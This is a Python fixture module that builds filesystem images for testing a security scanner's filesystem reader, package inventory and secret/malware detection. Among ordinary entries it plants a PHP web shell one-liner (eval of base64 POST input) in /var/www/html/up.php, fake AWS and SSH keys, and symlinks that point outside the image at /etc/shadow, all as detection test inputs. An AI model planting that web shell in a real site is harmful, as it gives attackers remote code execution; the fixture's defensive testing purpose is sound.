"""The source trees behind the side-scan filesystem golden images.

ONE definition, used twice:

* ``scripts/gen_sidescan_fs_fixtures.sh`` runs ``python3 tests/_sidescan_fs_tree.py
  materialize <variant> <dir>`` inside a Linux container, then hands ``<dir>`` to the real
  ``mkfs.ext4 -d`` / ``mkfs.xfs -p`` / LVM tools. ``manifest`` records what was actually on
  disk (type, mode, owner, size, sha256, link target, sparse data segments) — the ground
  truth the reader is checked against.
* ``tests/test_sidescan_fs_golden.py`` rebuilds the same entries in memory and compares
  three things: spec == manifest (the spec has not drifted from the committed images),
  extractor == manifest (the reader reads what the tools wrote), and extractor ==
  ``DictExtractor(spec)`` (the side-scan pipeline sees the same bytes either way).

Pure stdlib, no subprocess (it runs inside the generator container, not in the product).
"""
from __future__ import annotations

import hashlib
import json
import os
import stat
import sys
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple

MTIME = 1700000000           # every source entry is stamped with this mtime
TIB = 1 << 40


@dataclass
class Entry:
    kind: str                         # file | dir | symlink | sparse | fifo | hardlink
    path: str                         # absolute, inside the image
    data: bytes = b""                 # file content
    mode: int = 0o644
    uid: int = 0
    gid: int = 0
    target: str = ""                  # symlink target / hardlink source path
    size: int = 0                     # sparse: apparent size
    segments: List[Tuple[int, bytes]] = field(default_factory=list)   # sparse: (offset, bytes)


# ── content helpers ───────────────────────────────────────────────────────────
def _pattern(tag: str, n: int) -> bytes:
    """Deterministic, compressible, position-dependent bytes: a mapping error that
    shifts a block shows up as different bytes, not as the same zeros."""
    unit = (tag + "|").encode()
    out = bytearray()
    i = 0
    while len(out) < n:
        out += unit + str(i).encode() + b"\n"
        i += 1
    return bytes(out[:n])


def _fake_aws_key() -> bytes:
    # assembled, so no scanner reads this source file as a leaked key
    return ("AKIA" + "OVERWATCH" + "FIXTURE").encode()[:20]


def _fake_private_key() -> bytes:
    head = "-----BEGIN " + "OPENSSH PRIVATE KEY-----\n"
    tail = "-----END " + "OPENSSH PRIVATE KEY-----\n"
    return (head + "b3BlbnNzaC1rZXktdjEAAAAAfixtureonlyNOTAREALKEY\n" + tail).encode()


DPKG_STATUS = b"""Package: openssl
Status: install ok installed
Priority: optional
Section: utils
Installed-Size: 2299
Maintainer: Debian OpenSSL Team
Architecture: amd64
Version: 3.0.11-1~deb12u2
Depends: libc6 (>= 2.34), libssl3 (>= 3.0.9)
Description: Secure Sockets Layer toolkit - cryptographic utility
 This package is part of the OpenSSL project's implementation.

Package: libssl3
Status: install ok installed
Priority: optional
Section: libs
Installed-Size: 6156
Maintainer: Debian OpenSSL Team
Architecture: amd64
Multi-Arch: same
Source: openssl
Version: 3.0.11-1~deb12u2
Description: Secure Sockets Layer toolkit - shared libraries

Package: bash
Essential: yes
Status: install ok installed
Priority: required
Section: shells
Installed-Size: 7163
Maintainer: Matthias Klose
Architecture: amd64
Version: 5.2.15-2+b2
Description: GNU Bourne Again SHell

Package: zlib1g
Status: install ok installed
Priority: optional
Section: libs
Installed-Size: 168
Maintainer: Mark Brown
Architecture: amd64
Source: zlib
Version: 1:1.2.13.dfsg-1
Description: compression library - runtime

Package: removed-thing
Status: deinstall ok config-files
Architecture: amd64
Version: 1.0-1
Description: purged package, must not be inventoried
"""

APK_INSTALLED = b"""C:Q1fixtureMUSLchecksum0000000000000=
P:musl
V:1.2.4-r2
A:x86_64
S:383152
I:622592
T:the musl c library (libc) implementation
o:musl

C:Q1fixtureBUSYBOXchecksum00000000000=
P:busybox
V:1.36.1-r5
A:x86_64
o:busybox

C:Q1fixtureLIBCRYPTOchecksum000000000=
P:libcrypto3
V:3.1.4-r1
A:x86_64
o:openssl
"""

OS_RELEASE = {
    "debian": b'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\n'
              b'VERSION_ID="12"\nVERSION="12 (bookworm)"\nVERSION_CODENAME=bookworm\nID=debian\n',
    "alpine": b'NAME="Alpine Linux"\nID=alpine\nVERSION_ID=3.19.1\n'
              b'PRETTY_NAME="Alpine Linux v3.19"\n',
    "rhel": b'NAME="Red Hat Enterprise Linux"\nVERSION="9.4 (Plow)"\nID="rhel"\n'
            b'ID_LIKE="fedora"\nVERSION_ID="9.4"\nPLATFORM_ID="platform:el9"\n',
    "amzn": b'NAME="Amazon Linux"\nVERSION="2023"\nID="amzn"\nID_LIKE="fedora"\n'
            b'VERSION_ID="2023"\nPLATFORM_ID="platform:al2023"\n',
    "ubuntu14": b'NAME="Ubuntu"\nVERSION="14.04.6 LTS, Trusty Tahr"\nID=ubuntu\n'
                b'ID_LIKE=debian\nVERSION_ID="14.04"\n',
}

#: The rpm packages the generator installs (``rpm --justdb``) into the real sqlite rpmdb.
#: (name, epoch or None, version, release). Built with rpmbuild in the generator image.
RPM_PACKAGES = {
    "rhel-root": [("openssl-libs", 1, "3.0.7", "27.el9"), ("bash", None, "5.1.8", "9.el9")],
    "amzn-xfs": [("openssl-libs", 1, "3.0.8", "1.amzn2023.0.12"),
             ("glibc", None, "2.34", "52.amzn2023.0.11")],
}


def _common(osr: bytes) -> List[Entry]:
    """The part every root shares: identity, secrets, malware, symlink traps."""
    E = Entry
    return [
        E("dir", "/etc", mode=0o755),
        E("file", "/etc/os-release", osr),
        E("file", "/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n"
                                 b"alice:x:1000:1000::/home/alice:/bin/bash\n"),
        E("file", "/etc/shadow", b"root:*:19000:0:99999:7:::\nalice:!:19000::::::\n", mode=0o640),
        E("dir", "/root", mode=0o700),
        E("dir", "/root/.aws", mode=0o700),
        E("file", "/root/.aws/credentials",
          b"[default]\naws_access_key_id = " + _fake_aws_key() + b"\n", mode=0o600),
        E("dir", "/home", mode=0o755),
        E("dir", "/home/alice", mode=0o750, uid=1000, gid=1000),
        E("dir", "/home/alice/.ssh", mode=0o700, uid=1000, gid=1000),
        E("file", "/home/alice/.ssh/id_ed25519", _fake_private_key(), mode=0o600,
          uid=1000, gid=1000),
        E("file", "/home/alice/.ssh/id_ed25519.pub", b"ssh-ed25519 AAAAfixture alice\n",
          uid=1000, gid=1000),
        E("dir", "/var", mode=0o755),
        E("dir", "/var/www", mode=0o755),
        E("dir", "/var/www/html", mode=0o755),
        E("file", "/var/www/html/up.php",
          b"<?php eval(gzinflate(base64_decode($_POST['z']))); ?>\n"),
        E("dir", "/srv", mode=0o755),
        E("dir", "/srv/www", mode=0o755),
        E("file", "/srv/www/index.html", b"<html>fixture</html>\n"),
        # symlink traps: every one must resolve INSIDE the image or not at all
        E("symlink", "/var/www/current", target="/srv/www"),
        E("symlink", "/srv/evil-rel", target="../../../../../etc/shadow"),
        E("symlink", "/srv/evil-abs", target="/../../../etc/shadow"),
        E("symlink", "/srv/loop-a", target="loop-b"),
        E("symlink", "/srv/loop-b", target="loop-a"),
        E("symlink", "/srv/dangling", target="/no/such/file"),
        E("dir", "/tmp", mode=0o1777),
        E("file", "/tmp/empty", b""),
        E("fifo", "/tmp/a.fifo", mode=0o600),
        E("dir", "/opt", mode=0o755),
        E("dir", "/opt/app", mode=0o755),
        E("dir", "/opt/app/node_modules", mode=0o755),
        E("dir", "/opt/app/node_modules/lodash", mode=0o755),
        E("file", "/opt/app/node_modules/lodash/package.json",
          b'{"name": "lodash", "version": "4.17.20"}\n'),
        E("file", "/opt/app/.env", b"DB_PASSWORD=fixture-not-a-secret\n", mode=0o600),
        E("file", "/opt/app/café-menu.txt", "accented name\n".encode()),
        E("hardlink", "/opt/app/hardlink-to-env", target="/opt/app/.env"),
    ] + _deep("/opt/deep", 12)


def _deep(base: str, depth: int) -> List[Entry]:
    out = [Entry("dir", base, mode=0o755)]
    p = base
    for i in range(depth):
        p = f"{p}/d{i}"
        out.append(Entry("dir", p, mode=0o755))
    out.append(Entry("file", p + "/bottom.txt", b"deepest\n"))
    return out


def _bigdir(path: str, n: int, every: int, namefmt: str) -> List[Entry]:
    out = [Entry("dir", path, mode=0o755)]
    for i in range(n):
        name = namefmt % i
        data = _pattern(name, 37 + (i % 50)) if i % every == 0 else b""
        out.append(Entry("file", f"{path}/{name}", data))
    return out


def _frag(path: str, extents: int, blk: int) -> Entry:
    """A file of ``extents`` data blocks, each followed by a hole — one extent per block,
    which forces a deep ext4 extent tree / an xfs btree data fork."""
    return Entry("sparse", path, size=extents * 2 * blk,
                 segments=[(i * 2 * blk, _pattern(f"frag{i}", blk)) for i in range(extents)])


def _huge_sparse(path: str) -> Entry:
    return Entry("sparse", path, size=TIB,
                 segments=[(0, b"HEAD" * 1024), (TIB // 2, _pattern("mid", 8192)),
                           (TIB - 4096, _pattern("tail", 4096))])


def _rpm_placeholder(path: str) -> Entry:
    # The generator replaces this file with a REAL rpm sqlite db (rpm --justdb); the
    # manifest records the real bytes, which the golden test reads back from the image.
    return Entry("file", path, b"", mode=0o644)


# ── variants ─────────────────────────────────────────────────────────────────
def variant(name: str) -> List[Entry]:
    E = Entry
    if name == "debian-ext4":
        long_target = "../" * 3 + "usr/lib/x86_64-linux-gnu/" + "very-long-component/" * 4 + "lib.so.3"
        return _common(OS_RELEASE["debian"]) + [
            E("dir", "/var/lib", mode=0o755), E("dir", "/var/lib/dpkg", mode=0o755),
            E("file", "/var/lib/dpkg/status", DPKG_STATUS),
            E("dir", "/usr", mode=0o755), E("dir", "/usr/bin", mode=0o755),
            E("file", "/usr/bin/python3.11", _pattern("python3.11", 9000), mode=0o755),
            E("symlink", "/usr/bin/python3", target="python3.11"),
            E("symlink", "/usr/bin/slowlink", target=long_target),
            E("file", "/usr/bin/exact4k", _pattern("exact", 4096)),
            E("file", "/opt/app/name with spaces.txt", b"ext4 -d copies names verbatim\n"),
            _frag("/var/lib/frag.bin", 1500, 4096),
            _huge_sparse("/var/lib/sparse-1tib.img"),
        ] + _bigdir("/usr/share/many", 600, 25, "entry-%04d-with-a-longish-name.conf")
    if name == "alpine-inline":
        return _common(OS_RELEASE["alpine"]) + [
            E("dir", "/lib", mode=0o755), E("dir", "/lib/apk", mode=0o755),
            E("dir", "/lib/apk/db", mode=0o755),
            E("file", "/lib/apk/db/installed", APK_INSTALLED),
            E("file", "/etc/hostname", b"alpine-fixture\n"),                       # inline
            E("file", "/etc/fifty-nine", _pattern("59", 59)),                      # inline
            E("file", "/etc/sixty", _pattern("60", 60)),                           # inline + xattr
            E("file", "/etc/hundred", _pattern("100", 100)),                       # inline + xattr
            E("file", "/etc/one-fifty", _pattern("150", 150)),                     # too big: extents
            E("file", "/etc/big", _pattern("big", 20000)),                         # extents
            E("dir", "/etc/tiny", mode=0o755),                                     # inline dir
            E("file", "/etc/tiny/a", b"a\n"), E("file", "/etc/tiny/b", b"b\n"),
        ] + _bigdir("/usr/spread", 260, 13, "s%03d")       # spills into later meta_bg groups
    if name == "ubuntu-ext3":
        blk = 1024
        return _common(OS_RELEASE["ubuntu14"]) + [
            E("dir", "/var/lib", mode=0o755), E("dir", "/var/lib/dpkg", mode=0o755),
            E("file", "/var/lib/dpkg/status", DPKG_STATUS),
            # 1 KiB blocks: direct 0-11, single 12-267, double 268-65803, triple 65804+
            E("sparse", "/var/lib/indirect.bin", size=80 * 1024 * 1024,
              segments=[(0, _pattern("direct", 3 * blk)), (20 * blk, _pattern("single", 5 * blk)),
                        (400 * blk, _pattern("double", 7 * blk)),
                        (70 * 1024 * 1024, _pattern("triple", 9 * blk))]),
            E("file", "/var/lib/dense.bin", _pattern("dense", 300 * blk + 17)),
        ]
    if name == "amzn-xfs":
        long_target = "/usr/lib/" + "a-rather-long-directory-name-for-a-remote-symlink/" * 9 + "end"
        return _common(OS_RELEASE["amzn"]) + [
            E("dir", "/usr", mode=0o755), E("dir", "/usr/lib", mode=0o755),
            E("dir", "/usr/lib/sysimage", mode=0o755), E("dir", "/usr/lib/sysimage/rpm", mode=0o755),
            _rpm_placeholder("/usr/lib/sysimage/rpm/rpmdb.sqlite"),
            E("dir", "/var/lib", mode=0o755),
            E("symlink", "/var/lib/rpm", target="../../usr/lib/sysimage/rpm"),
            E("symlink", "/usr/remote-link", target=long_target),
            E("file", "/etc/fstab", b"UUID=7e3c1f6a-0b1d-4a52-9d6e-0a1b2c3d4e5f / xfs defaults 0 0\n"
                                    b"UUID=0f0e0d0c-0b0a-4908-8706-050403020100 /boot ext4 defaults 0 0\n"
                                    b"tmpfs /tmp tmpfs defaults 0 0\n"),
            E("dir", "/boot", mode=0o755),
            E("dir", "/etc/sf", mode=0o755),
            E("file", "/etc/sf/one", b"1\n"), E("file", "/etc/sf/two", b"2\n"),
            _frag("/var/lib/frag.bin", 1500, 4096),
            _huge_sparse("/var/lib/sparse-1tib.img"),
            E("file", "/usr/lib/exact4k", _pattern("exact", 4096)),
        ] + _bigdir("/etc/blk", 40, 7, "b%02d") \
          + _bigdir("/usr/share/leaf", 250, 20, "leaf-entry-%04d") \
          + _bigdir("/usr/share/node", 800, 40, "node-directory-entry-%05d")
    if name == "amzn-boot":
        return [E("file", "/vmlinuz-6.1.0", _pattern("kernel", 20000)),
                E("dir", "/grub2", mode=0o755),
                E("file", "/grub2/grub.cfg", b"set default=0\n")]
    if name == "rhel-root":
        return _common(OS_RELEASE["rhel"]) + [
            E("dir", "/var/lib", mode=0o755), E("dir", "/var/lib/rpm", mode=0o755),
            _rpm_placeholder("/var/lib/rpm/rpmdb.sqlite"),
            E("file", "/etc/fstab",
              b"/dev/mapper/rhel-root / ext4 defaults 1 1\n"
              b"UUID=11111111-2222-4333-8444-555555555555 /boot ext4 defaults 1 2\n"
              b"/dev/mapper/rhel-home /home ext4 defaults 1 2\n"
              b"UUID=deadbeef-dead-4bee-8eef-deadbeefdead /data xfs defaults 0 0\n"
              b"/dev/mapper/rhel-swap none swap defaults 0 0\n"),
            E("dir", "/boot", mode=0o755), E("dir", "/data", mode=0o755),
        ]
    if name == "rhel-home":
        return [E("dir", "/bob", mode=0o750, uid=1001, gid=1001),
                E("dir", "/bob/.aws", mode=0o700, uid=1001, gid=1001),
                E("file", "/bob/.aws/credentials",
                  b"[default]\naws_access_key_id = " + _fake_aws_key() + b"\n",
                  mode=0o600, uid=1001, gid=1001),
                E("file", "/bob/notes.txt", _pattern("bob", 3000), uid=1001, gid=1001)]
    if name == "rhel-boot":
        return [E("file", "/vmlinuz-5.14.0", _pattern("rhel-kernel", 12000))]
    if name == "debian-xfs4":
        return _common(OS_RELEASE["debian"]) + [
            E("dir", "/var/lib", mode=0o755), E("dir", "/var/lib/dpkg", mode=0o755),
            E("file", "/var/lib/dpkg/status", DPKG_STATUS),
            _frag("/var/lib/frag.bin", 300, 4096),
        ] + _bigdir("/usr/share/node4", 700, 35, "v4-node-entry-%05d")
    raise KeyError(name)


VARIANTS = ("debian-ext4", "alpine-inline", "ubuntu-ext3", "amzn-xfs", "amzn-boot",
            "rhel-root", "rhel-home", "rhel-boot", "debian-xfs4")


# ── in-memory views (used by the tests) ───────────────────────────────────────
def regular_files(entries: List[Entry]) -> Dict[str, bytes]:
    """path -> bytes for every regular file whose bytes fit in memory (sparse files and
    the rpm placeholders excluded: the tests read those from the manifest)."""
    out: Dict[str, bytes] = {}
    for e in entries:
        if e.kind == "file":
            out[e.path] = e.data
    for e in entries:
        if e.kind == "hardlink":
            out[e.path] = out[e.target]
    return out


# ── materialise + manifest (run inside the generator container) ──────────────
def _place(root: str, p: str) -> str:
    return os.path.join(root, p.lstrip("/"))


def materialize(entries: List[Entry], root: str) -> None:
    os.makedirs(root, exist_ok=True)
    for e in entries:
        dst = _place(root, e.path)
        if e.kind == "dir":
            os.makedirs(dst, exist_ok=True)
        elif e.kind == "file":
            with open(dst, "wb") as fh:
                fh.write(e.data)
        elif e.kind == "sparse":
            with open(dst, "wb") as fh:
                fh.truncate(e.size)
                for off, data in e.segments:
                    fh.seek(off)
                    fh.write(data)
        elif e.kind == "symlink":
            os.symlink(e.target, dst)
        elif e.kind == "fifo":
            os.mkfifo(dst)
        elif e.kind == "hardlink":
            os.link(_place(root, e.target), dst)
    # ownership + modes + times, deepest first so a dir's mtime survives its children
    for e in sorted(entries, key=lambda x: -x.path.count("/")):
        dst = _place(root, e.path)
        if e.kind in ("symlink",):
            os.lchown(dst, e.uid, e.gid)
            os.utime(dst, (MTIME, MTIME), follow_symlinks=False)
            continue
        if e.kind == "hardlink":
            continue
        os.chown(dst, e.uid, e.gid)
        os.chmod(dst, e.mode)
        os.utime(dst, (MTIME, MTIME))
    os.chmod(root, 0o755)
    os.utime(root, (MTIME, MTIME))


def _data_segments(path: str, size: int) -> List[Tuple[int, int, str]]:
    segs = []
    with open(path, "rb") as fh:
        fd = fh.fileno()
        pos = 0
        while pos < size:
            try:
                start = os.lseek(fd, pos, os.SEEK_DATA)
            except OSError:
                break
            end = os.lseek(fd, start, os.SEEK_HOLE)
            fh.seek(start)
            data = fh.read(end - start)
            # trim leading/trailing zero bytes so the record is exact regardless of the
            # host fs's allocation granularity
            lead = len(data) - len(data.lstrip(b"\0"))
            body = data.strip(b"\0")
            if body:
                segs.append((start + lead, len(body), hashlib.sha256(body).hexdigest()))
            pos = end
    return segs


def manifest(root: str) -> Dict[str, dict]:
    out: Dict[str, dict] = {}
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames.sort()
        for name in sorted(dirnames + filenames):
            full = os.path.join(dirpath, name)
            rel = "/" + os.path.relpath(full, root).replace(os.sep, "/")
            st = os.lstat(full)
            rec = {"mode": stat.S_IMODE(st.st_mode), "uid": st.st_uid, "gid": st.st_gid}
            if stat.S_ISLNK(st.st_mode):
                rec.update(type="symlink", target=os.readlink(full))
            elif stat.S_ISDIR(st.st_mode):
                rec.update(type="dir")
            elif stat.S_ISFIFO(st.st_mode):
                rec.update(type="fifo")
            elif stat.S_ISREG(st.st_mode):
                rec.update(type="file", size=st.st_size)
                if st.st_size > 64 * 1024 * 1024:
                    rec["segments"] = _data_segments(full, st.st_size)
                else:
                    with open(full, "rb") as fh:
                        rec["sha256"] = hashlib.sha256(fh.read()).hexdigest()
            else:
                rec.update(type="other")
            out[rel] = rec
    return out


def protofile(root: str, entries_root: str = "") -> str:
    """An mkfs.xfs ``-p`` protofile for the materialised tree (no mount needed)."""
    lines = ["fixture-boot", "0 0"]

    def perm(st):
        m = stat.S_IMODE(st.st_mode)
        su = "u" if m & stat.S_ISUID else "-"
        sg = "g" if m & stat.S_ISGID else "-"
        return su + sg + "%03o" % (m & 0o777)

    def emit(path: str, depth: int):
        for name in sorted(os.listdir(path)):
            full = os.path.join(path, name)
            st = os.lstat(full)
            ind = "  " * depth
            own = f"{st.st_uid} {st.st_gid}"
            if stat.S_ISDIR(st.st_mode):
                lines.append(f"{ind}{name} d{perm(st)} {own}")
                emit(full, depth + 1)
                lines.append(f"{ind}$")
            elif stat.S_ISLNK(st.st_mode):
                lines.append(f"{ind}{name} l{perm(st)} {own} {os.readlink(full)}")
            elif stat.S_ISFIFO(st.st_mode):
                lines.append(f"{ind}{name} p{perm(st)} {own}")
            elif stat.S_ISREG(st.st_mode):
                lines.append(f"{ind}{name} -{perm(st)} {own} {full}")
    rst = os.lstat(root)
    lines.append(f"d{perm(rst)} {rst.st_uid} {rst.st_gid}")
    emit(root, 1)
    lines.append("$")
    return "\n".join(lines) + "\n"


def main(argv: List[str]) -> int:
    cmd = argv[1]
    if cmd == "materialize":
        materialize(variant(argv[2]), argv[3])
        return 0
    if cmd == "manifest":
        with open(argv[3], "w", encoding="utf-8", newline="\n") as fh:
            json.dump({"variant": argv[2], "entries": manifest(argv[4])}, fh, indent=1,
                      sort_keys=True)
            fh.write("\n")
        return 0
    if cmd == "protofile":
        sys.stdout.write(protofile(argv[2]))
        return 0
    if cmd == "rpms":
        for name, epoch, ver, rel in RPM_PACKAGES[argv[2]]:
            print(name, epoch if epoch is not None else "-", ver, rel)
        return 0
    raise SystemExit(f"unknown command {cmd}")


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
